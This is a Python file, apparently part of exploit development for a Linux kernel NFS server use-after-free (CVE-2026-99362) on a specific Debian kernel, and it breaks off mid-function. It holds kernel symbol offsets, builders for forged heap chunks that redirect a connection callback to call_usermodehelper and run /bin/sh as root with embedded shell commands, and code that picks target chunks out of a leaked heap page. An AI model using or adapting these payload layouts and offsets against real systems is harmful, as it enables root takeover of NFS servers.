#!/usr/bin/env python3
"""model_d2_singleton.py -- byte-exact model of the *singleton* end-game
for CVE-2026-99362 on 5.10.0-46-cloud-amd64 (Debian 5.10.262-1).

This is the successor of model_d1final.py.  It models the design in which
S = A+0x40 and T = A+0x80 are **not conns**: they are plain 64-byte chunks
(14-gid group_infos) that are on no list at all.  A is the *only* conn of a
fresh transport X, so X's xpt_users is a singleton
(list.next == list.prev == X+0x1e0).

Every kernel behaviour modelled here was read out of the shipped binaries
(see the citations in verify_disasm.py-style comments below):

  struct layouts      pahole -C <name> on vmlinux / sunrpc.ko / nfsd.ko
  vmlinux  _text = 0xffffffff81000000  (System.map)
    __list_del_entry_valid   _text+0x4fc410   cold @ +0x8986c2 (printk;ud2)
    call_usermodehelper_exec_work  _text+0x9cdc0
    call_usermodehelper_exec_async _text+0x9d020
    groups_alloc             _text+0xb08d0  __kmalloc(8+4*n, 0x412cc0)
    groups_free -> kvfree
    "/bin/sh"                _text+0x10753d1
  sunrpc.ko
    svc_xprt_init    +0x2e420  memset(xprt,0,0x210); kref=1 @0x10;
                               INIT_LIST_HEAD(0x18) INIT_LIST_HEAD(0x28)
                               INIT_LIST_HEAD(0x80) INIT_LIST_HEAD(0x1e0);
                               spin_lock_init(0x70); set_bit(XPT_BUSY,0x38)
    svc_delete_xprt  +0x2ed80  (order reproduced in Lab.svc_delete_xprt)
    svc_xprt_put     +0x2eac0  kref @0x10, ==1 -> svc_xprt_free
    svc_xprt_free    +0x2e9b0  never touches xpt_users
    svcauth_unix_accept +0x22c20  ngroups<=0x10, groups_alloc(ngroups),
                                  gids stored at +8+4*i, groups_sort()
    svc_tcp_recvfrom +0x21ae3  set_bit(XPT_CLOSE) on EOF
  nfsd.ko
    alloc_conn       +0x2f680  kmalloc(0x40,GFP_KERNEL); svc_xprt_get;
                               conn->cn_xprt=@0x10; INIT_LIST_HEAD(0x18);
                               cn_flags(byte)=@0x38
    nfsd4_init_conn  +0x324d0  cn_session=@0x30; list_add(conn,se_conns@0x98);
                               cn_xpt_user.callback=@0x28=nfsd4_conn_lost;
                               list_add(u@0x18, xpt_users@0x1e0)
    nfsd4_conn_lost  +0x2fe10  list_del(cn_persession); POISON; svc_xprt_put;
                               kfree(conn); nfsd4_probe_callback
    nfsd4_del_conns  +0x301c0  per conn: list_del_init(conn), then
                               list_del_init(conn+0x18) under xpt_lock,
                               svc_xprt_put(cn_xprt), kfree(conn)
    nfsd4_put_session_locked +0x322c0  nfsd4_del_conns first, then per slot:
                               atomic_dec_and_test(cr_group_info) ->
                               groups_free ; kfree(raw) ; kfree(principal) ;
                               kfree(targ) ; gss_mech_put ; kfree(slot)
    nfsd4_process_open1 +0x37530  owner name: kmemdup(op_owner.data,len,GFP_KERNEL)
                               (the only kmalloc-64 of the OPEN path)
    nfsd4_decode_opaque +0x278a0  64-byte owner name stays zero-copy (points
                               into the rq buffer); span case -> svcxdr_tmpalloc
                               which is __kmalloc(len+8) => kmalloc-96, and is
                               freed at the end of the op.
"""

import sys

# ---------------------------------------------------------------------------
# offsets  (pahole, shipped debug info)
# ---------------------------------------------------------------------------
CN = 0x40                                   # kmalloc-64 object size

XP_CLASS, XP_OPS, XP_REF = 0x00, 0x08, 0x10  # kref is 4 bytes at 0x10
XP_LIST, XP_READY, XP_FLAGS = 0x18, 0x28, 0x38
XP_SERVER, XP_LOCK, XP_AUTH, XP_DEFERRED = 0x40, 0x70, 0x78, 0x80
XP_USERS, XP_NET, XP_CRED, XP_BC = 0x1e0, 0x1f0, 0x1f8, 0x200
XP_SIZE = 0x210

XPT_BUSY, XPT_CLOSE, XPT_TEMP, XPT_DEAD = 0, 2, 4, 6

C_PERS, C_XPRT, C_U, C_SES, C_FLAGS = 0x00, 0x10, 0x18, 0x30, 0x38
U_NX, U_PR, U_CB = 0x18, 0x20, 0x28           # &conn->cn_xpt_user

SE_REF, SE_FLAGS, SE_CLIENT, SE_CONNS = 0x00, 0x28, 0x30, 0x98
SE_SLOTS, SE_SLOTCNT = 0xb0, 0x5c
SESSION_EXPIRED = 0x10
CL_LOCK = 0x360

SL_GI, SL_RAW, SL_PRIN, SL_TARG, SL_GSS = 0x10, 0x20, 0x28, 0x30, 0x38

# struct subprocess_info, offsets relative to u = conn + 0x18
S_WDATA, S_WNEXT, S_WPREV, S_WFUNC = 0x00, 0x08, 0x10, 0x18
S_COMPLETE, S_PATH, S_ARGV, S_ENVP = 0x20, 0x28, 0x30, 0x38
S_WAIT, S_RETVAL, S_INIT, S_CLEANUP, S_DATA = 0x40, 0x44, 0x48, 0x50, 0x58

POISON1, POISON2 = 0xDEAD000000000100, 0xDEAD000000000122
UMH_WAIT_PROC = 0x2
CLONE_PARENT_SIGCHLD = 0x8011

KTEXT = 0xFFFF_FFFF_8100_0000
OFF_CUMH = 0x9_CDC0
OFF_ASYNC = 0x9_D020
OFF_SH = 0x107_53D1
OFF_GROUPS_ALLOC = 0xB_08D0
MODLO, MODHI = 0xFFFF_FFFF_C000_0000, 0xFFFF_FFFF_F000_0000
HLO, HHI = 0xFFFF_8000_0000_0000, 0xFFFF_C900_0000_0000

# our magic 14 aux gids (must be sent in any order: groups_sort() sorts them)
MAGIC_GIDS = tuple(range(0x4E20, 0x4E20 + 14))          # 20000..20013


class Bug(Exception):
    """fatal list corruption -> printk + ud2 (CONFIG_DEBUG_LIST)."""


class Fault(Exception):
    """wild access / wild call / kfree of an interior pointer."""


class Abort(Exception):
    """exploit-side abort: the leaked page does not match the premise."""


# ---------------------------------------------------------------------------
# memory with read/write tracing
# ---------------------------------------------------------------------------
class Mem:
    def __init__(self):
        self.pg = {}
        self.names = {}
        self.text = {}
        self.rd = set()
        self.wr = set()
        self.freed = set()          # objects the kernel kfree()d
        self.trace = False

    def map(self, addr, size, name=None, fill=0):
        p = addr & ~0xFFF
        for a in range(p, (addr + size + 0xFFF) & ~0xFFF, 0x1000):
            self.pg.setdefault(a, bytearray([fill]) * 0x1000)
            if name:
                self.names[a] = name
        return addr

    def unmap(self, addr, size=CN):
        p = addr & ~0xFFF
        for a in range(p, (addr + size + 0xFFF) & ~0xFFF, 0x1000):
            self.pg.pop(a, None)
            self.names.pop(a, None)

    def _at(self, addr, n=1):
        p = addr & ~0xFFF
        pg = self.pg.get(p)
        if pg is None:
            raise Fault("access to %#x (%d bytes) in unmapped page" % (addr, n))
        off = addr - p
        if off + n > 0x1000:
            raise Fault("access crosses into unmapped page at %#x" % addr)
        if self.trace:
            self.rd.update(range(addr, addr + n))
        return pg, off

    def get(self, addr, n):
        pg, off = self._at(addr, n)
        return bytes(pg[off:off + n])

    def q(self, addr):
        return int.from_bytes(self.get(addr, 8), "little")

    def d(self, addr):
        return int.from_bytes(self.get(addr, 4), "little")

    def b(self, addr):
        return self.get(addr, 1)[0]

    def put(self, addr, data):
        pg, off = self._at(addr, len(data))
        if self.trace:
            self.wr.update(range(addr, addr + len(data)))
        pg[off:off + len(data)] = data

    def wq(self, addr, v):
        self.put(addr, (v & (2 ** 64 - 1)).to_bytes(8, "little"))

    def wd(self, addr, v):
        self.put(addr, (v & 0xFFFF_FFFF).to_bytes(4, "little"))

    def wb(self, addr, v):
        self.put(addr, bytes([v & 0xFF]))

    def inc32(self, addr):
        self.wd(addr, (self.d(addr) + 1) & 0xFFFF_FFFF)

    def dec32(self, addr):
        """atomic_dec_and_test() -> True when the new value is 0."""
        v = (self.d(addr) - 1) & 0xFFFF_FFFF
        self.wd(addr, v)
        return v == 0

    def cstr(self, addr, limit=256):
        out = b""
        while len(out) < limit:
            c = self.get(addr + len(out), 1)
            if c == b"\0":
                return out
            out += c
        return out

    def call(self, addr, *args):
        fn = self.text.get(addr)
        if fn is None:
            raise Fault("wild call to %#x" % addr)
        return fn(*args)

    def is_canon(self, v):
        return HLO <= v < HHI or KTEXT <= v < MODHI + 0x2000_0000

    def is_text(self, v):
        return KTEXT <= v < MODHI + 0x2000_0000

    def is_heap(self, v):
        return HLO <= v < HHI


# ---------------------------------------------------------------------------
# list primitives, exactly as the shipped code implements them
# ---------------------------------------------------------------------------
def valid_del(m, e):
    """__list_del_entry_valid: vmlinux+0x4fc410; every cold path is ud2."""
    nxt, prv = m.q(e), m.q(e + 8)
    if nxt == 0:
        raise Bug("list_del corruption, %#x->next is NULL" % e)
    if prv == 0:
        raise Bug("list_del corruption, %#x->prev is NULL" % e)
    if nxt == POISON1:
        raise Bug("list_del corruption, %#x->next is LIST_POISON1" % e)
    if prv == POISON2:
        raise Bug("list_del corruption, %#x->prev is LIST_POISON2" % e)
    if m.q(prv) != e:
        raise Bug("list_del corruption, %#x->prev->next is %#x, but should be %#x"
                  % (e, prv, m.q(prv)))
    if m.q(nxt + 8) != e:
        raise Bug("list_del corruption, %#x->next->prev is %#x, but should be %#x"
                  % (e, nxt, m.q(nxt + 8)))
    return True


def list_add(m, new, head):
    """__list_add(new, head, head->next) -- list_add() adds at the head."""
    nxt = m.q(head)
    m.wq(new, nxt)
    m.wq(new + 8, head)
    m.wq(nxt + 8, new)
    m.wq(head, new)


def list_del(m, e, poison=True):
    nxt, prv = m.q(e), m.q(e + 8)
    m.wq(prv, nxt)
    m.wq(nxt + 8, prv)
    if poison:
        m.wq(e, POISON1)
        m.wq(e + 8, POISON2)


def list_del_init(m, e):
    nxt, prv = m.q(e), m.q(e + 8)
    m.wq(prv, nxt)
    m.wq(nxt + 8, prv)
    m.wq(e, e)
    m.wq(e + 8, e)


def list_init(m, head):
    m.wq(head, head)
    m.wq(head + 8, head)


def list_empty(m, head):
    return m.q(head) == head


# ---------------------------------------------------------------------------
# the three blobs
# ---------------------------------------------------------------------------
def layout_A(pers, persp, xp, cumh, stamp=0):
    """chunk A: a conn that stays a conn (surgical overwrite).

    0x00 cn_persession.next   real (copied from the leak)
    0x08 cn_persession.prev   real
    0x10 cn_xprt              real   (X)
    0x18 u.list.next          real   (X+0x1e0, singleton)
    0x20 u.list.prev          real   (X+0x1e0, singleton)
    0x28 u.callback           call_usermodehelper_exec_work
    0x30 cn_session / work.func   stamp  (dead on our path)
    0x38 cn_flags / complete      0      (MUST be 0)
    """
    b = bytearray(CN)
    for v in (pers, persp, xp, cumh):
        assert v and v & 7 == 0, "misaligned pointer"
    b[0x00:0x08] = pers.to_bytes(8, "little")
    b[0x08:0x10] = persp.to_bytes(8, "little")
    b[0x10:0x18] = xp.to_bytes(8, "little")
    b[0x18:0x20] = (xp + XP_USERS).to_bytes(8, "little")
    b[0x20:0x28] = (xp + XP_USERS).to_bytes(8, "little")
    b[0x28:0x30] = cumh.to_bytes(8, "little")
    b[0x30:0x38] = (stamp & 0xFFFF_FFFF_FFFF_FFFF).to_bytes(8, "little")
    b[0x38:0x40] = bytes(8)
    return bytes(b)


def layout_S(t, sh, stamp=0):
    """chunk S = A+0x40 = subprocess_info+0x28.

    path(S+0x00) argv(S+0x08) envp(S+0x10) wait(S+0x18) retval(S+0x1c)
    init(S+0x20) cleanup(S+0x28) data(S+0x30) ; S+0x38 is past sub_info.
    """
    b = bytearray(CN)
    b[0x00:0x08] = sh.to_bytes(8, "little")            # path
    b[0x08:0x10] = t.to_bytes(8, "little")             # argv  -> chunk T
    b[0x10:0x18] = (t + 0x18).to_bytes(8, "little")    # envp  -> {NULL}
    b[0x18:0x20] = bytes(8)                            # wait=0 retval=0
    b[0x20:0x28] = bytes(8)                            # init    = NULL
    b[0x28:0x30] = bytes(8)                            # cleanup = NULL
    b[0x30:0x38] = bytes(8)                            # data    = NULL
    b[0x38:0x40] = (stamp & 0xFFFF_FFFF_FFFF_FFFF).to_bytes(8, "little")
    return bytes(b)


T_CMD = 0x23            # the command string lives at T+0x23


def layout_T(t, sh, cmd, stamp=None):
    """chunk T = A+0x80: argv[0..3] array, "-c", the command.

    0x00 argv[0] = "/bin/sh"
    0x08 argv[1] = T+0x20 ("-c")
    0x10 argv[2] = T+0x23 (cmd)
    0x18 argv[3] = NULL   == envp[0]
    0x20 "-c\\0"
    0x23 cmd bytes (NUL terminated)
    """
    if b"\0" in cmd:
        raise ValueError("command contains NUL")
    tail = 0x40 if stamp is None else 0x38
    if T_CMD + len(cmd) + 1 > tail:
        raise ValueError("command too long: %d (max %d with%s stamp)"
                         % (len(cmd), tail - T_CMD - 1,
                            "out" if stamp is None else ""))
    b = bytearray(CN)
    b[0x00:0x08] = sh.to_bytes(8, "little")
    b[0x08:0x10] = (t + 0x20).to_bytes(8, "little")
    b[0x10:0x18] = (t + T_CMD).to_bytes(8, "little")
    b[0x18:0x20] = bytes(8)                            # argv[3] == envp[0]
    b[0x20:0x23] = b"-c\0"
    b[T_CMD:T_CMD + len(cmd)] = cmd
    if stamp is not None:
        b[0x38:0x40] = (stamp & 0xFFFF_FFFF_FFFF_FFFF).to_bytes(8, "little")
    return bytes(b)


CMD = b"id>/srv/nfs/shared/r"                   # 20 bytes, fits either way
CMD_LONG = b"sh</srv/nfs/shared/payload"        # 26 bytes, needs stamp=None


# ---------------------------------------------------------------------------
# kernel object scaffolding
# ---------------------------------------------------------------------------
class Lab:
    def __init__(self, slide=0x3B00_0000, trace=False):
        self.m = Mem()
        self.slide = slide
        self.T = trace
        self.log = []
        self.execs = []
        self.threads = []
        self.freed = []          # order of kfree() calls (kernel side)
        self.kactions = []       # ('groups_free'|'kfree'|'put', addr)
        self.mem = 0xFFFF_8880_0000_0000
        self.next_va = self.mem
        self.CUMH = KTEXT + slide + OFF_CUMH
        self.ASYNC = KTEXT + slide + OFF_ASYNC
        self.SH = KTEXT + slide + OFF_SH
        self.GALLOC = KTEXT + slide + OFF_GROUPS_ALLOC
        self.m.map(self.CUMH, 0x100, "vmlinux .text")
        self.m.text[self.CUMH] = self.umh_exec_work
        self.m.text[self.ASYNC] = self.umh_exec_async
        self.m.map(self.SH, 0x40, "vmlinux .rodata")
        self.m.put(self.SH, b"/bin/sh\0")
        self.NFSD = 0xFFFF_FFFF_C0_300000              # module load base
        self.CONNLOST = self.NFSD + 0x2FE10
        self.m.map(self.CONNLOST, 0x100, "nfsd.ko .text")
        self.m.text[self.CONNLOST] = self.nfsd4_conn_lost
        self.RETFN = KTEXT + slide + 0x1_000000        # a plain 'ret'
        self.m.map(self.RETFN, 0x100, "vmlinux .text")
        self.m.text[self.RETFN] = lambda *a: None
        self.xprts = {}

    # -- helpers -----------------------------------------------------------
    def out(self, *a):
        s = " ".join(str(x) for x in a)
        self.log.append(s)
        if self.T:
            print(s)

    def region(self, size, name):
        a = self.next_va
        self.next_va += (size + 0xFFF) & ~0xFFF
        self.m.map(a, size, name)
        return a

    def _reg(self, addr, name):
        """register a kmalloc'd object so it is mappable by size class"""
        self.m.map(addr, 1, name)      # page may already exist

    # -- objects -----------------------------------------------------------
    def new_xprt(self, name, temp=True):
        x = self.region(0x400, "svc_xprt")
        m = self.m
        m.put(x, bytes(XP_SIZE))                      # memset(xprt,0,0x210)
        m.wq(x + XP_CLASS, self.NFSD + 0x400)         # class (module .data)
        m.wq(x + XP_OPS, self.NFSD + 0x500)           # ops
        m.wd(x + XP_REF, 1)                           # refcount_set(1)
        list_init(m, x + XP_LIST)                     # xpt_list
        list_init(m, x + XP_READY)                    # xpt_ready
        list_init(m, x + XP_DEFERRED)                 # xpt_deferred
        list_init(m, x + XP_USERS)                    # xpt_users  <-- key
        f = 1 << XPT_BUSY
        if temp:
            f |= 1 << XPT_TEMP
        m.wq(x + XP_FLAGS, f)
        m.wq(x + XP_SERVER, self.region(0x100, "svc_serv"))
        m.wq(x + XP_NET, 0)
        m.wq(x + XP_CRED, 0)
        m.wq(x + XP_AUTH, 0)
        m.wq(x + XP_BC, 0)
        m.wd(x + XP_LOCK, 0)
        self.xprts[name] = x
        return x

    def new_client(self):
        clp = self.region(0x400, "nfs4_client")
        self.m.wd(clp + CL_LOCK, 0)
        return clp

    def new_session(self, clp, nslots=8):
        ses = self.region(0x200 + 8 * nslots, "nfsd4_session")
        m = self.m
        m.wd(ses + SE_REF, 1)
        m.wd(ses + SE_FLAGS, 0)
        m.wq(ses + SE_CLIENT, clp)
        list_init(m, ses + SE_CONNS)
        m.wd(ses + SE_SLOTCNT, nslots)
        for i in range(nslots):
            slot = self.region(0x80, "nfsd4_slot")
            m.put(slot, bytes(0x60))
            m.wq(ses + SE_SLOTS + 8 * i, slot)
        return ses

    def slot(self, ses, i):
        return self.m.q(ses + SE_SLOTS + 8 * i)

    # -- kmalloc-64 --------------------------------------------------------
    def alloc_chunk(self, addr, name):
        self._reg(addr, name)

    # -- conn (alloc_conn + nfsd4_init_conn) -------------------------------
    def alloc_conn(self, addr, xprt, flags=0):
        m = self.m
        m.put(addr, bytes(CN))                     # fresh kmalloc
        m.inc32(xprt + XP_REF)                     # svc_xprt_get
        m.wq(addr + C_XPRT, xprt)
        m.wb(addr + C_FLAGS, flags)
        list_init(m, addr + C_U)                   # INIT_LIST_HEAD(u.list)
        self._reg(addr, "nfsd4_conn")
        return addr

    def init_conn(self, conn, ses):
        m = self.m
        clp = m.q(ses + SE_CLIENT)
        m.wd(clp + CL_LOCK, 1)                     # spin_lock(&cl_lock)
        m.wq(conn + C_SES, ses)
        list_add(m, conn + C_PERS, ses + SE_CONNS)  # __nfsd4_hash_conn
        m.wd(clp + CL_LOCK, 0)
        m.wq(conn + C_U + S_WPREV, self.CONNLOST)  # u.callback
        xp = m.q(conn + C_XPRT)
        m.wd(xp + XP_LOCK, 1)
        if m.q(xp + XP_FLAGS) >> XPT_CLOSE & 1:
            m.wd(xp + XP_LOCK, 0)
            self.nfsd4_conn_lost(conn + C_U)       # -ENOTCONN path
            return -107
        list_add(m, conn + C_U, xp + XP_USERS)     # register_xpt_user
        m.wd(xp + XP_LOCK, 0)
        return 0

    # -- group_info --------------------------------------------------------
    def new_group_info(self, addr, gids, holder_slot):
        """groups_alloc(n)+groups_sort(): usage=1 (holder), ngroups=n, gids."""
        m = self.m
        self._reg(addr, "group_info")
        m.put(addr, bytes(8 + 4 * len(gids)))
        m.wd(addr, 1)
        m.wd(addr + 4, len(gids))
        for i, g in enumerate(sorted(gids)):
            m.wd(addr + 8 + 4 * i, g)
        m.inc32(addr)                              # DRC keeps a reference
        return addr

    # -- kfree -------------------------------------------------------------
    def kfree(self, addr, label="kfree"):
        """SLUB free of a kmalloc object: s->offset == 0 for the kmalloc
        caches, so the first word becomes the (hardened) freelist pointer."""
        m = self.m
        if addr in m.freed:
            raise Fault("double free of %#x" % addr)
        m.freed.add(addr)
        m.wq(addr, (addr * 0x9E3779B97F4A7C15 ^ 0x5DEECE66D)
             & 0xFFFF_FFFF_FFFF_FFFF)
        self.kactions.append((label, addr))
        return addr

    # -- svc_xprt refcount -------------------------------------------------
    def svc_xprt_put(self, x):
        m = self.m
        old = m.d(x + XP_REF)
        m.wd(x + XP_REF, (old - 1) & 0xFFFF_FFFF)
        if old == 1:
            self.out("   svc_xprt_put(%#x): kref 1->0 -> svc_xprt_free" % x)
            self.svc_xprt_free(x)
        return old

    def svc_xprt_free(self, x):
        """svc_xprt_free +0x2e9b0: never reads xpt_users."""
        m = self.m
        m.q(x + XP_OPS)                 # xpt_ops (for the trace)
        m.q(x + XP_CRED)
        m.q(x + XP_NET)
        self.out("   svc_xprt_free(%#x)" % x)
        m.freed.add(x)

    # -- the walk ----------------------------------------------------------
    def call_xpt_users(self, x, dry=False):
        m = self.m
        head = x + XP_USERS
        self.out("   call_xpt_users(xprt=%#x) head=%#x ref=%d"
                 % (x, head, m.d(x + XP_REF)))
        m.wd(x + XP_LOCK, 1)                        # spin_lock(&xpt_lock)
        n = 0
        while not list_empty(m, head):
            n += 1
            u = m.q(head)
            self.out("   [%d] u=%#x head->next=%#x head->prev=%#x"
                     % (n, u, m.q(head), m.q(head + 8)))
            valid_del(m, u)
            nxt, prv = m.q(u), m.q(u + 8)
            self.out("       __list_del_entry_valid OK "
                     "(prev(%#x)->next==u, next(%#x)->prev==u)" % (prv, nxt))
            m.wq(prv, nxt)
            m.wq(nxt + 8, prv)
            cb = m.q(u + 0x10)
            m.wq(u, u)
            m.wq(u + 8, u)
            self.out("       unlink+list_del_init; callback=%#x(rdi=%#x)"
                     % (cb, u))
            if dry:
                self.out("       [dry run: callback not called]")
            else:
                m.call(cb, u)
        m.wd(x + XP_LOCK, 0)
        self.out("   head empty -> spin_unlock")
        return n

    # -- svc_delete_xprt ---------------------------------------------------
    def svc_delete_xprt(self, x):
        m = self.m
        self.out("svc_delete_xprt(%#x)" % x)
        serv = m.q(x + XP_SERVER)
        old = m.q(x + XP_FLAGS)
        if old >> XPT_DEAD & 1:
            self.out("   XPT_DEAD already set -> plain return (no BUG)")
            return
        m.wq(x + XP_FLAGS, old | (1 << XPT_DEAD))
        m.q(x + XP_OPS)                              # xpo_detach (real op)
        self.out("   xpo_detach(xprt); xpt_bc_xprt=%#x" % m.q(x + XP_BC))
        assert m.q(x + XP_BC) == 0, "bc_xprt set -> extra teardown"
        m.wd(serv + 0x10, 1)                          # spin_lock_bh(sv_lock)
        valid_del(m, x + XP_LIST)
        list_del_init(m, x + XP_LIST)
        if not list_empty(m, x + XP_READY):
            raise Bug("BUG_ON(!list_empty(&xpt_ready))")
        if m.q(x + XP_FLAGS) >> XPT_TEMP & 1:
            m.wd(serv + 0x50, m.d(serv + 0x50) - 1)   # sv_tmpcnt--
        m.wd(serv + 0x10, 0)
        self.out("   xpt_list unlinked, xpt_ready empty, sv_tmpcnt--, "
                 "deferred queue empty")
        self.call_xpt_users(x)
        self.svc_xprt_put(x)

    # -- nfsd callbacks ----------------------------------------------------
    def nfsd4_conn_lost(self, u):
        m = self.m
        conn = u - C_U
        ses = m.q(conn + C_SES)
        clp = m.q(ses + SE_CLIENT)
        self.out("       nfsd4_conn_lost(conn=%#x) ses=%#x" % (conn, ses))
        m.wd(clp + CL_LOCK, 1)
        if m.q(conn) != conn:
            valid_del(m, conn)
            nxt, prv = m.q(conn), m.q(conn + 8)
            m.wq(prv, nxt)
            m.wq(nxt + 8, prv)
            m.wq(conn, POISON1)
            m.wq(conn + 8, POISON2)
            self.svc_xprt_put(m.q(conn + C_XPRT))
            self.kfree(conn)
        m.wd(clp + CL_LOCK, 0)

    def nfsd4_del_conns(self, ses):
        m = self.m
        head = ses + SE_CONNS
        clp = m.q(ses + SE_CLIENT)
        self.out("   nfsd4_del_conns(ses=%#x)" % ses)
        m.wd(clp + CL_LOCK, 1)
        while not list_empty(m, head):
            conn = m.q(head)
            self.out("     conn=%#x cn_xprt=%#x u.list=(%#x,%#x)"
                     % (conn, m.q(conn + C_XPRT), m.q(conn + C_U),
                        m.q(conn + C_U + 8)))
            valid_del(m, conn)
            nxt, prv = m.q(conn), m.q(conn + 8)
            m.wq(prv, nxt)
            m.wq(nxt + 8, prv)
            list_del_init(m, conn)
            m.wd(clp + CL_LOCK, 0)
            xp = m.q(conn + C_XPRT)
            m.wd(xp + XP_LOCK, 1)               # spin_lock(&xpt_lock)
            valid_del(m, conn + C_U)
            nxt, prv = m.q(conn + C_U), m.q(conn + C_U + 8)
            m.wq(prv, nxt)
            m.wq(nxt + 8, prv)
            list_del_init(m, conn + C_U)
            m.wd(xp + XP_LOCK, 0)
            self.svc_xprt_put(m.q(conn + C_XPRT))
            self.kfree(conn)
            m.wd(clp + CL_LOCK, 1)
        m.wd(clp + CL_LOCK, 0)

    def put_session_locked(self, ses):
        """nfsd4_put_session_locked +0x322c0 when se_ref hits 0."""
        m = self.m
        if m.d(ses + SE_REF) != 0:
            m.wd(ses + SE_REF, m.d(ses + SE_REF) - 1)
            if m.d(ses + SE_REF):
                return
        if not (m.d(ses + SE_FLAGS) & SESSION_EXPIRED):
            return
        self.nfsd4_del_conns(ses)
        for i in range(m.d(ses + SE_SLOTCNT)):
            slot = self.slot(ses, i)
            gi = m.q(slot + SL_GI)
            if gi:
                if m.dec32(gi):
                    self.out("     slot[%d] groups_free(%#x)" % (i, gi))
                    self.kfree(gi, label="groups_free")
                else:
                    self.out("     slot[%d] put_group_info(%#x) (still held)"
                             % (i, gi))
                    self.kactions.append(("gi_put", gi))
            for off, what in ((SL_RAW, "kfree"), (SL_PRIN, "kfree"),
                              (SL_TARG, "kfree")):
                v = m.q(slot + off)
                if v:
                    self.out("     slot[%d] %s(%#x)" % (i, what, v))
                    self.kfree(v)
                m.wq(slot + off, 0)
            m.wq(slot + SL_GI, 0)
            self.kfree(slot)

    # -- usermodehelper (vmlinux+0x9cdc0 / +0x9d020) -----------------------
    def umh_exec_work(self, sub, thread_fails=False):
        m = self.m
        self.out("       call_usermodehelper_exec_work(work=%#x)" % sub)
        if m.b(sub + S_WAIT) & UMH_WAIT_PROC:
            raise Fault("UMH_WAIT_PROC path (kernel_wait) entered")
        if thread_fails:                            # kernel_thread() < 0
            m.wd(sub + S_RETVAL, -11 & 0xFFFF_FFFF)
            c = m.q(sub + S_COMPLETE)
            m.wq(sub + S_COMPLETE, 0)
            if c:
                self.out("       complete(%#x)" % c)
                m.call(self.RETFN)
                return
            cl = m.q(sub + S_CLEANUP)
            if cl:
                self.out("       cleanup=%#x" % cl)
                m.call(cl, sub)
            self.out("       [failure path] kfree(%#x) <- INTERIOR POINTER"
                     % sub)
            raise Fault("kernel_thread failed -> interior kfree(conn+0x18)")
        self.out("       -> kernel_thread(exec_async, %#x, 0x8011)" % sub)
        self.threads.append(sub)

    def umh_exec_async(self, sub, exec_fails=False):
        m = self.m
        self.out("   [thread] call_usermodehelper_exec_async(%#x)" % sub)
        init = m.q(sub + S_INIT)
        if init:
            self.out("       init=%#x -> indirect call(sub,cred)" % init)
            m.call(init, sub)
        path = m.q(sub + S_PATH)
        argv = m.q(sub + S_ARGV)
        envp = m.q(sub + S_ENVP)
        p = m.cstr(path)
        av = []
        if argv:
            i = 0
            while True:
                q = m.q(argv + 8 * i)
                if q == 0:
                    break
                av.append(m.cstr(q))
                i += 1
        ev = []
        if envp:
            i = 0
            while True:
                q = m.q(envp + 8 * i)
                if q == 0:
                    break
                ev.append(m.cstr(q))
                i += 1
        self.out("       path=%r argv=%r envp=%r"
                 % (p, [x.decode("latin1") for x in av],
                    [x.decode("latin1") for x in ev]))
        if exec_fails or p != b"/bin/sh":
            self.out("       execve(%r) -> ENOENT: failure path" % p)
            m.wd(sub + S_RETVAL, -2 & 0xFFFF_FFFF)
            if m.b(sub + S_WAIT) & UMH_WAIT_PROC:
                raise Fault("UMH_WAIT_PROC after failed exec")
            c = m.q(sub + S_COMPLETE)
            m.wq(sub + S_COMPLETE, 0)
            if c:
                m.call(self.RETFN)
                return
            cl = m.q(sub + S_CLEANUP)
            if cl:
                self.out("       cleanup=%#x" % cl)
                m.call(cl, sub)
            self.out("       [failure path] kfree(%#x) <- INTERIOR POINTER"
                     % sub)
            raise Fault("exec failed -> interior kfree(conn+0x18)")
        self.execs.append((p, av, ev))
        self.out("       => ROOT EXEC /bin/sh %s"
                 % " ".join(x.decode("latin1") for x in av[1:]))

    def run_threads(self):
        while self.threads:
            self.umh_exec_async(self.threads.pop(0))

    # -- consequences lifecycle -------------------------------------------
    def destroy_session(self, ses):
        m = self.m
        m.wd(ses + SE_FLAGS, m.d(ses + SE_FLAGS) | SESSION_EXPIRED)
        m.wd(ses + SE_REF, 0)
        self.put_session_locked(ses)


# ---------------------------------------------------------------------------
# the blob test (task 4): decide A / S / T from the leak alone
# ---------------------------------------------------------------------------
def look(data, off, n=8):
    return int.from_bytes(data[off:off + n], "little")


def is_conn_rec(b, o):
    """Return a dict if b[o:o+0x40] is internally consistent as a nfsd4_conn."""
    if o < 0 or o + CN > len(b):
        return None
    pers, persp = look(b, o + 0x00), look(b, o + 0x08)
    xp, ses = look(b, o + 0x10), look(b, o + 0x30)
    ux, up = look(b, o + 0x18), look(b, o + 0x20)
    cb = look(b, o + 0x28)
    flags = look(b, o + 0x38, 1)
    if not (HLO <= xp < HHI):
        return None
    if not (HLO <= ses < HHI):
        return None
    if not (MODLO <= cb < MODHI):
        return None
    if flags not in (0, 1):
        return None
    head = xp + XP_USERS
    single = (ux == head and up == head)
    return dict(o=o, addr=None, pers=pers, persp=persp, xp=xp, ses=ses,
                ux=ux, up=up, cb=cb, flags=flags, singleton=single)


def is_group_info(b, o, gids):
    """14-gid group_info with our magic gids (usage, ngroups, sorted gids)."""
    if o < 0 or o + 8 + 4 * len(gids) > len(b):
        return None
    usage = look(b, o, 4)
    n = look(b, o + 4, 4)
    if n != len(gids):
        return None
    if usage == 0 or usage > 0x10000:        # a freed chunk has a falsified fp
        return None
    got = tuple(look(b, o + 8 + 4 * i, 4) for i in range(n))
    if got != tuple(sorted(gids)):
        return None
    return dict(o=o, usage=usage, ngroups=n, gids=got)


def pick_triple(blob, base, gids=MAGIC_GIDS, need_singleton=True):
    """Find (A,S,T) in one leaked page.

    Every condition below is checkable from the blob alone and is a *necessary*
    condition for the end-game:
      * A at page offset o, o+0xc0 <= 0x1000 (the three chunks are in one slab
        page, so they cannot straddle a page boundary);
      * A is a conn record with a module callback -> it is an allocated conn;
      * A->u.list.next == A->u.list.prev == A->cn_xprt+0x1e0  ->  xpt_users of
        X is a singleton whose only entry is A  (this is *exactly* the
        condition __list_del_entry_valid(A) needs);
      * A+0x40 and A+0x80 are *our* 14-gid group_infos -> they are allocated,
        they are kmalloc-64, and they are on no list (hence freeing them
        cannot corrupt any list), and they are unambiguously ours.
    """
    reasons = []
    for o in range(0, 0x1000 - 3 * CN + 1, 8):
        if o + 3 * CN > 0x1000:
            break
        a = is_conn_rec(blob, o)
        if not a:
            continue
        a["addr"] = base + o
        if need_singleton and not a["singleton"]:
            reasons.append("A@%#x: u.list (%#x,%#x) != xprt+0x1e0=%#x (not a "
                           "singleton)" % (base + o, a["ux"], a["up"],
                                           a["xp"] + XP_USERS))
            continue
        if a["ux"] != a["up"]:
